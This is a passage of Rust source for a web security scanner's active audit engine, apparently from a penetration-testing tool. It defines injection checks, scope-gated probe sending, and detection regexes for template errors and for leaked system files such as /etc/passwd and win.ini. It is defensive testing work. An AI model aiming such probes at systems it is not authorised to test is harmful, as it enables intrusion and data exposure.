//! Native active audit engine.
//!
//! Derives insertion points from recorded requests (query, form, JSON, XML, cookies, selected
//! headers, path segments), sends bounded probes through the scope-gated replay path, and turns
//! confirmed differential evidence into findings. Every probe is recorded as Scanner traffic, so
//! each issue links to the exact request and response that prove it.

mod late;
mod points;
mod tries;
pub(crate) use late::callback_came;
pub use late::{CallbackTest, callback_test, payload_place, possible_attempts, settle_callbacks};
pub use points::is_encoded;
pub use points::{
    InsertionKind, InsertionPoint, ValueSpans, body_value_spans, cookie_value_spans, inject,
    insertion_points, target_value_spans,
};
use points::{Places, body_is, is_nested, limited_points, with_external_entity};
pub(crate) use points::{after_scheme, multipart_fields};
use tries::{RequestTries, Watch};

use std::collections::{BTreeMap, BTreeSet};
use std::sync::atomic::{AtomicBool, AtomicI64};
use std::sync::{Arc, LazyLock};

use domain::{
    FindingEvidenceRecord, FindingRecord, HeaderList, MachineResult, OastPayload, Role, StoreError,
    TryReason, VerdictSource, WorkspaceStore, compute_finding_fingerprint, finding_origin,
    fingerprint_id,
};
use policy::{ActionRisk, PolicyDecision};
use regex::{Regex, RegexBuilder};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use sha2::{Digest, Sha256};
use url::Url;

use crate::audit_config::{
    AuditExecutionConfig, AuditRoute, AuditStrategy, FrequentInsertionPointTracker,
    PayloadRelocationTarget, RelocatableRequest, RelocationPlace, apply_payload_relocation,
    validate_custom_header_name,
};
use crate::authz::{SavedIdentities, request_role};
use crate::intruder::{AttackContext, AttackControl};
use crate::login::{
    AccountLogin, AccountSend, Caller, LoginBudget, LoginContext, LoginUse, NotUsable,
    SessionRegistry, SignInMode, Slot, Standing, account_login, request_unsafe_to_follow, send_as,
    strip_all_sessions,
};
use crate::oast::generate_oast_identifier;
use crate::oast_server::{CallbackServer, ServerZone, Unheard};
use crate::replay::{
    ForeignHost, Refusals, ReplayError, ReplayOptions, ReplayRequest, asks_elsewhere,
    replay_with_options,
};
use crate::scan_report::{ScanEnding, Untested, UntestedReason};
use crate::sql_error::{self, SqlErrorKind};
use crate::suite::ToolSource;
use crate::templates::{ActiveScope, AuditTemplate, evaluate_yaml_template};
use crate::traffic_schema::{baseline_refusal, request_subjects, unanswered};

/// Hard ceiling on probes one audit may send.
pub const MAX_AUDIT_REQUESTS: usize = 50_000;
const MAX_BODY_FOR_ANALYSIS: usize = 2 * 1024 * 1024;
const SIMILARITY_SLACK_BYTES: usize = 24;

/// A recorded or crawled request the audit derives insertion points from.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct AuditRequest {
    pub method: String,
    pub url: String,
    #[serde(default)]
    pub headers: HeaderList,
    /// The bytes as they go on the wire, so that an upload stays itself.
    #[serde(default)]
    pub body: Vec<u8>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum CheckId {
    SqlError,
    SqlBoolean,
    SqlTime,
    XssReflected,
    PathTraversal,
    CommandInjection,
    TemplateInjection,
    OpenRedirect,
    HeaderInjection,
    XxeFile,
    OutOfBand,
    /// Request-level: an unkeyed header or parameter is reflected and served from cache to
    /// requests without it.
    CachePoisoning,
    /// An operator-defined active check (`AuditIssue::custom_id` names it). Not in `ALL`.
    Custom,
}

impl CheckId {
    pub const ALL: [Self; 12] = [
        Self::SqlError,
        Self::SqlBoolean,
        Self::SqlTime,
        Self::XssReflected,
        Self::PathTraversal,
        Self::CommandInjection,
        Self::TemplateInjection,
        Self::OpenRedirect,
        Self::HeaderInjection,
        Self::XxeFile,
        Self::OutOfBand,
        Self::CachePoisoning,
    ];

    #[must_use]
    pub const fn slug(self) -> &'static str {
        match self {
            Self::SqlError => "sql_injection_error",
            Self::SqlBoolean => "sql_injection_boolean",
            Self::SqlTime => "sql_injection_time",
            Self::XssReflected => "xss_reflected",
            Self::PathTraversal => "path_traversal",
            Self::CommandInjection => "os_command_injection",
            Self::TemplateInjection => "server_side_template_injection",
            Self::OpenRedirect => "open_redirect",
            Self::HeaderInjection => "http_header_injection",
            Self::XxeFile => "xxe",
            Self::OutOfBand => "out_of_band_interaction",
            Self::CachePoisoning => "web_cache_poisoning",
            Self::Custom => "custom_check",
        }
    }

    #[must_use]
    pub const fn title(self) -> &'static str {
        match self {
            Self::SqlError => "SQL injection (database error)",
            Self::SqlBoolean => "SQL injection (boolean condition)",
            Self::SqlTime => "SQL injection (time delay)",
            Self::XssReflected => "Reflected cross-site scripting",
            Self::PathTraversal => "Path traversal / file read",
            Self::CommandInjection => "OS command injection",
            Self::TemplateInjection => "Server-side template injection",
            Self::OpenRedirect => "Open redirection",
            Self::HeaderInjection => "HTTP response header injection",
            Self::XxeFile => "XML external entity injection",
            Self::OutOfBand => "Out-of-band interaction (SSRF / blind injection)",
            Self::CachePoisoning => "Web cache poisoning (unkeyed input)",
            Self::Custom => "Custom check",
        }
    }

    const fn severity(self) -> &'static str {
        match self {
            Self::SqlError
            | Self::SqlBoolean
            | Self::SqlTime
            | Self::CommandInjection
            | Self::TemplateInjection
            | Self::XxeFile => "critical",
            Self::PathTraversal | Self::OutOfBand | Self::CachePoisoning => "high",
            Self::XssReflected | Self::HeaderInjection => "medium",
            Self::OpenRedirect => "low",
            Self::Custom => "medium",
        }
    }

    /// Checks that wait for a delay; skipped by the fast strategy.
    const fn is_timing(self) -> bool {
        matches!(self, Self::SqlTime)
    }
}

/// The surest first.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Confidence {
    Certain,
    Firm,
    Tentative,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ActiveAuditConfig {
    #[serde(default)]
    pub strategy: AuditStrategy,
    /// Checks to run; empty runs every check.
    #[serde(default)]
    pub checks: Vec<CheckId>,
    /// Request headers treated as insertion points.
    #[serde(default = "default_test_headers")]
    pub test_headers: Vec<String>,
    /// Base URL of a reachable callback catcher (e.g. `http://127.0.0.1:PORT/cb`); enables
    /// out-of-band probes.
    #[serde(default)]
    pub oast_callback_base: Option<String>,
    /// DNS zone answered by a running DNS callback catcher (e.g. `oast.example.com`); out-of-band
    /// probes then use hosts under it, so a lookup is caught even when HTTP egress is blocked,
    /// and add `nslookup` command-injection probes.
    #[serde(default)]
    pub oast_dns_zone: Option<String>,
    /// The callback server whose hosts the out-of-band probes name, in place of this computer's
    /// own listeners.
    #[serde(default)]
    #[serde(skip)]
    pub oast_server: Option<CallbackServer>,
    /// Operator-defined checks with an `active` section.
    #[serde(default)]
    pub custom_checks: Vec<AuditTemplate>,
    #[serde(default = "default_delay_secs")]
    pub time_delay_secs: u64,
    #[serde(default = "default_max_requests")]
    pub max_requests: usize,
    /// Places each query, form and JSON parameter is also tried in.
    #[serde(default)]
    pub relocations: Vec<RelocationPlace>,
    /// How many times one unproven low or info alert is reported per origin; the rest are
    /// counted in [`AuditReport::folded`]. 0, the default, reports all.
    #[serde(default)]
    pub max_repeats: usize,
    /// The requests of the run that a form on a page makes. Of these a `400` or `422` to the
    /// request as it was is a refusal too: a bad anti-CSRF token is often answered so.
    #[serde(skip)]
    pub form_requests: Vec<AuditRequest>,
    /// Send as this account; without one, by the session rules. Not part of a saved config.
    #[serde(skip)]
    pub account: Option<AuditAccount>,
}

/// The account an audit acts as, by [`send_as`], with the store, blobs, bus and sessions of
/// its [`AttackContext`].
#[derive(Debug, Clone)]
pub struct AuditAccount {
    pub name: String,
    /// The sign-ins of this run, shared with the crawl before it.
    pub budget: Arc<LoginBudget>,
}

impl PartialEq for AuditAccount {
    fn eq(&self, other: &Self) -> bool {
        self.name == other.name && Arc::ptr_eq(&self.budget, &other.budget)
    }
}

impl Eq for AuditAccount {}

fn default_test_headers() -> Vec<String> {
    vec!["User-Agent".into(), "Referer".into()]
}

const fn default_delay_secs() -> u64 {
    5
}

const fn default_max_requests() -> usize {
    5_000
}

impl Default for ActiveAuditConfig {
    fn default() -> Self {
        Self {
            strategy: AuditStrategy::Balanced,
            checks: Vec::new(),
            test_headers: default_test_headers(),
            oast_callback_base: None,
            oast_dns_zone: None,
            oast_server: None,
            custom_checks: Vec::new(),
            time_delay_secs: default_delay_secs(),
            max_requests: default_max_requests(),
            relocations: Vec::new(),
            max_repeats: 0,
            form_requests: Vec::new(),
            account: None,
        }
    }
}

/// What an exchange shows in the proof of an issue.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ExchangeRole {
    /// It carries the payload, or shows its effect.
    Attack,
    /// The same request with a payload that must not have the effect.
    Control,
    /// An attack or a control sent again, with the same outcome.
    Repeat,
    /// The request as it was, before any payload.
    Base,
}

impl ExchangeRole {
    #[must_use]
    pub const fn label(self) -> &'static str {
        match self {
            Self::Attack => "attack",
            Self::Control => "control",
            Self::Repeat => "repeat",
            Self::Base => "baseline",
        }
    }
}

/// One exchange of an issue's proof. A check without a control has none with that role.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProofExchange {
    pub role: ExchangeRole,
    pub traffic_id: i64,
}

impl ProofExchange {
    const fn attack(traffic_id: i64) -> Self {
        Self {
            role: ExchangeRole::Attack,
            traffic_id,
        }
    }

    const fn control(traffic_id: i64) -> Self {
        Self {
            role: ExchangeRole::Control,
            traffic_id,
        }
    }

    const fn repeat(traffic_id: i64) -> Self {
        Self {
            role: ExchangeRole::Repeat,
            traffic_id,
        }
    }
}

/// The title of a database error that a quote causes and its control does too.
const SQL_LEAD_TITLE: &str = "Database error caused by a quote, injection not confirmed";

/// A confirmed problem with the proof needed to reproduce it.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct AuditIssue {
    pub check: CheckId,
    pub title: String,
    pub severity: String,
    pub confidence: Confidence,
    pub method: String,
    pub url: String,
    pub insertion_point: InsertionPoint,
    pub payload: String,
    /// Response substrings that prove the issue (for highlighting).
    pub evidence: Vec<String>,
    pub detail: String,
    /// The exchanges that prove it: an attack first, the request as it was last.
    pub exchanges: Vec<ProofExchange>,
    /// Finding id the issue was stored under, when persisted.
    pub finding_id: Option<String>,
    /// Template id of a custom check.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub custom_id: Option<String>,
}

impl AuditIssue {
    fn new(check: CheckId, req: &AuditRequest, point: InsertionPoint, found: Found) -> Self {
        let (title, severity) = if is_sql_lead(check, found.confidence) {
            (SQL_LEAD_TITLE, "medium")
        } else {
            (check.title(), check.severity())
        };
        Self {
            check,
            title: title.to_string(),
            severity: severity.to_string(),
            confidence: found.confidence,
            method: req.method.clone(),
            url: req.url.clone(),
            insertion_point: point,
            payload: found.payload,
            evidence: found.evidence,
            detail: found.detail,
            exchanges: found.exchanges,
            finding_id: None,
            custom_id: None,
        }
    }

    fn custom(
        tpl: &AuditTemplate,
        req: &AuditRequest,
        point: InsertionPoint,
        found: Found,
    ) -> Self {
        Self {
            title: tpl.name.clone(),
            severity: tpl.severity.clone(),
            custom_id: Some(tpl.id.clone()),
            ..Self::new(CheckId::Custom, req, point, found)
        }
    }

    /// The issue with `base`, the exchange of the request as it was, to compare with.
    fn beside(mut self, base: i64) -> Self {
        self.exchanges.push(ProofExchange {
            role: ExchangeRole::Base,
            traffic_id: base,
        });
        self
    }

    /// A database error alone, which the other SQL checks may still prove.
    const fn is_sql_lead(&self) -> bool {
        is_sql_lead(self.check, self.confidence)
    }

    /// The exchange that shows the issue. The request as it was shows nothing by itself.
    #[must_use]
    pub fn proof(&self) -> Option<i64> {
        self.exchanges
            .iter()
            .find(|exchange| exchange.role != ExchangeRole::Base)
            .map(|exchange| exchange.traffic_id)
    }

    /// Key for de-duplication and the stored finding's class.
    fn class(&self) -> String {
        self.custom_id.as_ref().map_or_else(
            || self.check.slug().to_string(),
            |id| format!("custom:{id}"),
        )
    }
}

/// The error check is sure of an injection or it has a lead.
const fn is_sql_lead(check: CheckId, confidence: Confidence) -> bool {
    matches!(check, CheckId::SqlError) && matches!(confidence, Confidence::Tentative)
}

/// One probe a custom check sent, for the test bench.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CustomCheckStep {
    pub insertion_point: Option<String>,
    pub payload: String,
    pub method: String,
    pub url: String,
    pub status: Option<u16>,
    pub length: usize,
    pub matched: bool,
    pub evidence: String,
    pub traffic_id: Option<i64>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CustomCheckTestReport {
    pub baseline_status: Option<u16>,
    /// The unmodified response already matches, so the check is skipped there.
    pub baseline_matched: bool,
    pub steps: Vec<CustomCheckStep>,
    pub issues: Vec<AuditIssue>,
    pub requests_sent: usize,
    pub error: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum AuditEvent {
    /// Work on base request `index` (0-based) started.
    Item {
        index: usize,
        total: usize,
        url: String,
        insertion_points: usize,
    },
    Issue {
        issue: Box<AuditIssue>,
    },
    /// The finding is stored, its exchanges are not attached to it.
    EvidenceNotStored {
        finding_id: String,
        reason: String,
    },
    Progress {
        requests_sent: usize,
    },
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct AuditReport {
    pub items_total: usize,
    /// Requests whose every input the scan meant to try was tried and answered.
    pub items_done: usize,
    pub requests_sent: usize,
    pub issues: Vec<AuditIssue>,
    pub untested: Untested,
    pub ending: ScanEnding,
    /// Requests left unscanned because they were refused; the scan itself finished.
    pub warning: Option<String>,
    /// Alerts past [`ActiveAuditConfig::max_repeats`], counted and not reported one by one.
    pub folded: Vec<FoldedAlert>,
}

/// Repeats of one unproven low or info alert that were counted only.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct FoldedAlert {
    pub title: String,
    pub origin: String,
    /// The input it repeats in; a request-level check's probe path.
    pub parameter: String,
    pub count: usize,
}

/// `req` with the parameter at `point` moved to `place`, and where it then is. `None` when
/// `place` cannot carry it: not a parameter, a body of another kind, or a value or header name
/// the relocation refuses.
fn relocate(
    req: &AuditRequest,
    point: &InsertionPoint,
    place: &RelocationPlace,
) -> Option<(AuditRequest, InsertionPoint)> {
    let rule = place.rule(point)?;
    // A value inside a parameter's own document is no parameter to take out.
    if is_nested(req, point) {
        return None;
    }
    // A field inside an array cannot be taken out: that would be a copy, not a move.
    if point.kind == InsertionKind::Json
        && let Ok(body) = serde_json::from_slice::<Value>(&req.body)
        && point
            .name
            .match_indices('/')
            .any(|(at, _)| body.pointer(&point.name[..at]).is_some_and(Value::is_array))
    {
        return None;
    }
    // A form body takes the place of a JSON object only, and of no other body.
    if matches!(rule.target, PayloadRelocationTarget::FormField(_)) && !req.body.is_empty() {
        let fits = if point.kind == InsertionKind::Json {
            serde_json::from_slice::<Value>(&req.body).is_ok_and(|body| body.is_object())
        } else {
            body_is(req, InsertionKind::Form)
        };
        if !fits {
            return None;
        }
    }
    let mut out = RelocatableRequest {
        method: req.method.clone(),
        url: req.url.clone(),
        headers: req.headers.clone(),
        body: req.body.clone(),
    };
    apply_payload_relocation(&mut out, &rule, &point.base_value).ok()?;
    let out = AuditRequest {
        method: out.method,
        url: out.url,
        headers: out.headers,
        body: out.body,
    };
    let (kind, name, position) = match rule.target {
        PayloadRelocationTarget::QueryParam(name) => {
            let url = Url::parse(&out.url).ok()?;
            let at = url.query_pairs().position(|(k, _)| k == name.as_str())?;
            (InsertionKind::Query, name, at)
        }
        PayloadRelocationTarget::FormField(name) => {
            let at =
                url::form_urlencoded::parse(&out.body).position(|(k, _)| k == name.as_str())?;
            (InsertionKind::Form, name, at)
        }
        PayloadRelocationTarget::JsonField(name) => (InsertionKind::Json, name, 0),
        PayloadRelocationTarget::Header(name) => (InsertionKind::Header, name, 0),
    };
    let point = InsertionPoint {
        kind,
        name,
        base_value: point.base_value.clone(),
        position,
    };
    Some((out, point))
}

/// A parameter moved to another place, tested as an input of its own.
struct Moved {
    req: AuditRequest,
    point: InsertionPoint,
    /// Index of the point it was moved from.
    source: usize,
    /// Says in an issue which move reached it.
    note: String,
}

const fn place_name(kind: InsertionKind) -> &'static str {
    match kind {
        InsertionKind::Query => "the query string",
        InsertionKind::Form => "the form body",
        InsertionKind::Json => "the JSON body",
        InsertionKind::Header => "a header",
        InsertionKind::Xml => "the XML body",
        InsertionKind::Cookie => "a cookie",
        InsertionKind::PathSegment => "the path",
        InsertionKind::Multipart => "the multipart body",
    }
}

// ---------------------------------------------------------------------------
// Detection rules (Penta-authored signatures)
// ---------------------------------------------------------------------------

struct Signatures {
    template_errors: Vec<Regex>,
    unix_passwd: Regex,
    win_ini: Regex,
}

static SIGNATURES: LazyLock<Signatures> = LazyLock::new(|| {
    let build = |p: &str| {
        RegexBuilder::new(p)
            .case_insensitive(true)
            .build()
            .unwrap_or_else(|_| unreachable!())
    };
    Signatures {
        template_errors: [
            r"jinja2\.exceptions\.\w+",
            r"TemplateSyntaxError",
            r"Twig[_\\]Error",
            r"freemarker\.core\.\w+Exception",
            r"FreeMarker template error",
            r"org\.apache\.velocity\.exception",
            r"Liquid::\w*Error",
            r"Smarty(?:Compiler)?Exception|Smarty error:",
            r"mako\.exceptions\.\w+",
            r"tornado\.template\.ParseError",
            r"org\.thymeleaf\.exceptions\.\w+",
            r"Parse error on line \d+:[\s\S]{0,200}Expecting",
            r"\(erb\):\d+: syntax error",
            r"django\.template\.exceptions\.TemplateSyntaxError",
            r"pug(?:\.compile)?.*Unexpected token|Error: [^\n]*\.(?:pug|jade):\d+",
            r"ejs:\d+[\s\S]{0,120}SyntaxError",
            r"Handlebars[\s\S]{0,80}(?:Parse error|Expecting)",
        ]
        .iter()
        .map(|p| build(p))
        .collect(),
        unix_passwd: build(r"root:[x*!]?:0:0:"),
        win_ini: build(r"\[fonts\]|; for 16-bit app support"),
    }
});

// ---------------------------------------------------------------------------
// Engine
// ---------------------------------------------------------------------------

pub(crate) struct Probe {
    pub(crate) status: u16,
    pub(crate) headers: HeaderList,
    pub(crate) body: String,
    pub(crate) duration_ms: u64,
    pub(crate) traffic_id: i64,
    /// It failed the login's check and was not cleared: nothing is clean by it.
    pub(crate) dead: bool,
    /// `duration_ms` is that of this one request: not so when it signed in or was sent twice.
    timed: bool,
}

impl Probe {
    fn header(&self, name: &str) -> Option<&str> {
        self.headers.get(name)
    }

    fn is_html(&self) -> bool {
        self.header("content-type")
            .is_none_or(|ct| ct.to_ascii_lowercase().contains("html"))
    }

    /// Body length with every reflection of `payload` removed, so reflected probes compare
    /// fairly against each other.
    fn len_without(&self, payload: &str) -> usize {
        if payload.is_empty() {
            self.body.len()
        } else {
            self.body.len() - self.body.matches(payload).count() * payload.len()
        }
    }
}

struct Baseline {
    probe: Probe,
    /// Both baseline fetches returned the same status and near-identical length.
    stable: bool,
    slowest_ms: u64,
    /// Why the server refused the request as it was, on either fetch: a single-use token is
    /// accepted once only.
    refusal: Option<TryReason>,
    /// Either fetch got `400` or `422`.
    rejected: bool,
}

fn similar(a: &Probe, a_payload: &str, b: &Probe, b_payload: &str) -> bool {
    let (la, lb) = (a.len_without(a_payload), b.len_without(b_payload));
    a.status == b.status && la.abs_diff(lb) <= SIMILARITY_SLACK_BYTES.max(la.max(lb) / 50)
}

/// Budgeted, scope-checked, paced sender shared by the audit-style engines.
pub(crate) struct Scan<'a, 'c> {
    ctx: AttackContext<'a>,
    /// Every request but the visitor's goes as this account.
    account: Option<&'a AuditAccount>,
    control: &'c AttackControl,
    budget: usize,
    pub(crate) sent: usize,
    /// Requests that got a response.
    answered: usize,
    /// A request was due and the budget had none left.
    exhausted: bool,
    /// What ended the scan early: History failed or a refusal. Nothing more is sent after it.
    pub(crate) halted: Option<ScanEnding>,
    /// Why the last request that got no response got none. Whoever works through the inputs
    /// takes it after each one.
    pub(crate) missed: Option<UntestedReason>,
    /// Why the last request that did not go out was refused.
    refused: Option<String>,
    /// The History row of the last request, when it went out and got no answer.
    unanswered: Option<i64>,
    /// What the check that is running sees, when its answer is to be recorded.
    watch: Option<tries::Watch>,
    /// Why a login could not sign in; nothing more is sent after it.
    pub(crate) signed_out: Option<String>,
    /// The header or cookie the next request tests, which no session fills.
    tested: Vec<Slot>,
    /// The next request goes without the login: it stands for a visitor.
    anonymous: bool,
    /// An answer failed the login's check and was not cleared: nothing is clean from it.
    pub(crate) dead: bool,
}

impl<'a, 'c> Scan<'a, 'c> {
    pub(crate) const fn new(
        ctx: AttackContext<'a>,
        control: &'c AttackControl,
        budget: usize,
    ) -> Self {
        Self {
            ctx,
            account: None,
            control,
            budget,
            sent: 0,
            answered: 0,
            exhausted: false,
            halted: None,
            missed: None,
            refused: None,
            unanswered: None,
            watch: None,
            signed_out: None,
            tested: Vec::new(),
            anonymous: false,
            dead: false,
        }
    }
}

impl<'a> Scan<'a, '_> {
    /// Why no further request goes out, once none does.
    pub(crate) fn over(&self) -> Option<UntestedReason> {
        match &self.halted {
            Some(ScanEnding::Refused { .. }) => Some(UntestedReason::NotSent),
            Some(_) => Some(UntestedReason::Stopped),
            None if self.signed_out.is_some() => Some(UntestedReason::SignInFailed),
            None if self.exhausted => Some(UntestedReason::BudgetSpent),
            None if self.control.is_stopped() => Some(UntestedReason::Stopped),
            None => None,
        }
    }

    pub(crate) fn ending(&self) -> ScanEnding {
        match &self.halted {
            Some(ending) => ending.clone(),
            None if self.exhausted => ScanEnding::BudgetSpent,
            None if self.control.is_stopped() => ScanEnding::Stopped,
            None => ScanEnding::Completed,
        }
    }

    /// [`Self::failure`] for a test whose report has no place to list a request as untested:
    /// a dead session and a stop that cut it short are said, not read as "nothing accepted".
    pub(crate) fn dead_failure(&self) -> Option<String> {
        if self.dead {
            return Some(
                "The session was dead: requests were answered as signed out, so the results say \
                 nothing."
                    .into(),
            );
        }
        self.failure().or_else(|| self.stopped_because())
    }

    /// Why the scan was stopped, unless the person stopped it alone.
    fn stopped_because(&self) -> Option<String> {
        (self.ending() == ScanEnding::Stopped)
            .then(|| self.control.stopped_because(self.ctx.policy))
            .flatten()
    }

    /// What went wrong, when History failed or the run was refused.
    pub(crate) fn failure(&self) -> Option<String> {
        self.ending().error().map(str::to_string)
    }

    /// Why nothing could be compared: what stopped or refused the send.
    pub(crate) fn no_baseline(&self) -> String {
        match (self.failure(), &self.refused) {
            (Some(failure), _) => failure,
            (None, Some(refused)) => format!("The baseline request was not sent: {refused}"),
            (None, None) => "The baseline request failed or is out of scope".to_string(),
        }
    }

    /// Whether one of `probes` took a time that is not its request's own, because a sign-in
    /// came in between. Such a time proves nothing, so the check is not a clean one.
    fn untimed(&mut self, probes: &[&Probe]) -> bool {
        let untimed = probes.iter().any(|probe| !probe.timed);
        if untimed {
            self.nothing_to_compare(UntestedReason::Untimed);
        }
        untimed
    }

    /// The running check cannot tell, for `reason`. A probe that got no answer says more.
    fn nothing_to_compare(&mut self, reason: UntestedReason) {
        self.missed.get_or_insert(reason);
        if let Some(watch) = &mut self.watch {
            watch.unstable = true;
        }
    }

    /// The exchange of the request just sent, whether or not it was answered.
    fn exchange(&self, probe: Option<&Probe>) -> Option<i64> {
        probe.map_or(self.unanswered, |probe| Some(probe.traffic_id))
    }

    /// Send `req`; without a response, `missed` says why.
    pub(crate) async fn send(&mut self, req: &AuditRequest) -> Option<Probe> {
        self.unanswered = None;
        // Boxed: every probe of every check is a copy of this future in its caller's frame.
        match Box::pin(self.answer(req)).await {
            Ok(probe) => {
                self.answered += 1;
                self.dead |= probe.dead;
                if let Some(watch) = &mut self.watch {
                    watch.attacks.push(probe.traffic_id);
                    if probe.dead {
                        watch.unheard = Some(TryReason::SessionExpired);
                    } else if let Some(reason) = unanswered(
                        &req.url,
                        probe.status,
                        probe.header("location").unwrap_or_default(),
                    ) {
                        watch.unheard = Some(reason);
                    }
                }
                Some(probe)
            }
            Err(reason) => {
                self.missed = Some(reason);
                if let Some(watch) = &mut self.watch {
                    watch.missed = Some(reason);
                }
                None
            }
        }
    }

    /// The scope refused a request with `reason`. A signed scope that no longer holds refuses
    /// every other too: the scan stops where it is, as it does when that stops all that sends.
    fn denied(&mut self, reason: String) -> UntestedReason {
        self.refused = Some(reason);
        if self.ctx.policy.signed_refusal().is_none() {
            return UntestedReason::NotSent;
        }
        self.halted = Some(ScanEnding::Stopped);
        UntestedReason::Stopped
    }

    async fn answer(&mut self, req: &AuditRequest) -> Result<Probe, UntestedReason> {
        if let Some(reason) = self.over() {
            return Err(reason);
        }
        if self.account.is_some()
            && !self.anonymous
            && Url::parse(&req.url).is_ok_and(|url| {
                request_unsafe_to_follow(&req.method, &url, &req.headers, &req.body)
            })
        {
            return Err(UntestedReason::UnsafeAsAccount);
        }
        if self.sent >= self.budget {
            self.exhausted = true;
            return Err(UntestedReason::BudgetSpent);
        }
        if !self.control.proceed().await {
            return Err(UntestedReason::Stopped);
        }
        if let PolicyDecision::Deny { reason } | PolicyDecision::RequireApproval { reason } =
            self.ctx.policy.evaluate_url(&req.url, ActionRisk::Active)
        {
            return Err(self.denied(reason));
        }
        let host = Url::parse(&req.url)
            .ok()
            .and_then(|u| u.host_str().map(str::to_string))
            .unwrap_or_default();
        let Some(_slot) = self.control.paced(self.ctx.pacer, &host).await else {
            return Err(UntestedReason::Stopped);
        };
        let acting = match self.account.filter(|_| !self.anonymous) {
            Some(account) => Some((account, self.login_of(account, &req.url)?)),
            None => None,
        };
        let mut replay = ReplayRequest {
            method: req.method.clone(),
            url: req.url.clone(),
            headers: req.headers.clone(),
            body: req.body.clone(),
        };
        // The visitor beside an account carries nobody's session.
        if self.anonymous
            && self.account.is_some()
            && let Err(why) = strip_all_sessions(self.ctx.store, &mut replay)
        {
            self.refused = Some(why);
            return Err(UntestedReason::NotSent);
        }
        self.sent += 1;
        let dead = AtomicBool::new(false);
        let unanswered = AtomicI64::new(0);
        // A virtual host found at an address is another site: nothing kept for the address goes
        // to it, neither a session rule nor a client certificate. An account goes only because it
        // was chosen for this run.
        let elsewhere = asks_elsewhere(&req.url, &req.headers);
        let options = ReplayOptions {
            blobs: self.ctx.blobs,
            bus: self.ctx.bus,
            tool_source: ToolSource::Scanner,
            foreign_host: ForeignHost::IfInScope,
            sessions: self.ctx.sessions,
            login: if self.anonymous || elsewhere {
                LoginUse::Off
            } else {
                LoginUse::Rules
            },
            host_in_tls: elsewhere,
            unanswered: Some(&unanswered),
            tested: &self.tested,
            dead_answer: Some(&dead),
            ..ReplayOptions::default()
        };
        let mut timed = true;
        let sent = match acting {
            None => {
                self.control
                    .in_flight(replay_with_options(
                        &replay,
                        self.ctx.policy,
                        self.ctx.store,
                        options,
                    ))
                    .await
            }
            Some((account, (sessions, login))) => {
                let send = AccountSend {
                    ctx: LoginContext {
                        policy: self.ctx.policy,
                        store: self.ctx.store,
                        blobs: self.ctx.blobs,
                        bus: self.ctx.bus,
                        vault_broker: None,
                    },
                    sessions,
                    caller: Caller::Run(Arc::clone(&account.budget)),
                    sign_in: SignInMode::May,
                    refused: &|_| false,
                    tested: &self.tested,
                };
                let answer = self
                    .control
                    .in_flight(send_as(&login, &replay, send, options))
                    .await;
                match answer {
                    Ok(answer)
                        if matches!(answer.standing, Some(Standing::Dead | Standing::Unknown)) =>
                    {
                        // A refusal that may be the session's says nothing of the input.
                        return Err(UntestedReason::SignInFailed);
                    }
                    Ok(answer) => {
                        timed = !(answer.signed_in_again || answer.sent_twice);
                        Ok(answer.response)
                    }
                    Err(error) => Err(error),
                }
            }
        };
        self.unanswered = Some(unanswered.into_inner()).filter(|row| *row > 0);
        let resp = match sent {
            Ok(resp) => resp,
            Err(err @ ReplayError::Unrecorded { .. }) => {
                self.halted = Some(ScanEnding::HistoryFailed {
                    reason: err.to_string(),
                });
                return Err(UntestedReason::Stopped);
            }
            Err(err @ (ReplayError::Vault(_) | ReplayError::Upstream(_))) => {
                self.halted = Some(ScanEnding::Refused {
                    reason: err.to_string(),
                });
                return Err(UntestedReason::NotSent);
            }
            Err(_) if self.control.is_stopped() => return Err(UntestedReason::Stopped),
            Err(ReplayError::SignIn {
                account,
                why,
                answer,
            }) => {
                self.signed_out = Some(format!("cannot sign in as {account}: {why}"));
                if let (Some(watch), Some(answer)) = (&mut self.watch, answer) {
                    watch.attacks.push(answer.traffic_id);
                }
                return Err(UntestedReason::SignInFailed);
            }
            Err(ReplayError::PolicyDenied(reason)) => return Err(self.denied(reason)),
            Err(ReplayError::InvalidUrl(..) | ReplayError::Store(_)) => {
                return Err(UntestedReason::NotSent);
            }
            Err(
                ReplayError::Dns(_)
                | ReplayError::Transport(_)
                | ReplayError::TimedOut(_)
                | ReplayError::Http2(_),
            ) => {
                return Err(UntestedReason::NoAnswer);
            }
        };
        if let Some(host) = Url::parse(&req.url)
            .ok()
            .and_then(|u| u.host_str().map(str::to_string))
        {
            self.ctx
                .pacer
                .record_status(&host, resp.status_code, resp.headers.get("retry-after"));
        }
        // What a check looks for may be in the part that never came. A longer answer than is
        // read is judged on its start, as any body over the limit below.
        if resp.broke_off() {
            self.unanswered = Some(resp.traffic_id);
            return Err(UntestedReason::NoAnswer);
        }
        let mut body = resp.body_utf8;
        if body.len() > MAX_BODY_FOR_ANALYSIS {
            let mut cut = MAX_BODY_FOR_ANALYSIS;
            while !body.is_char_boundary(cut) {
                cut -= 1;
            }
            body.truncate(cut);
        }
        Ok(Probe {
            status: resp.status_code,
            headers: resp.headers,
            body,
            duration_ms: resp.duration_ms,
            traffic_id: resp.traffic_id,
            dead: dead.into_inner(),
            timed,
        })
    }

    /// The account's login for `url`, and where its session is kept. An account that cannot
    /// be used ends the audit.
    fn login_of(
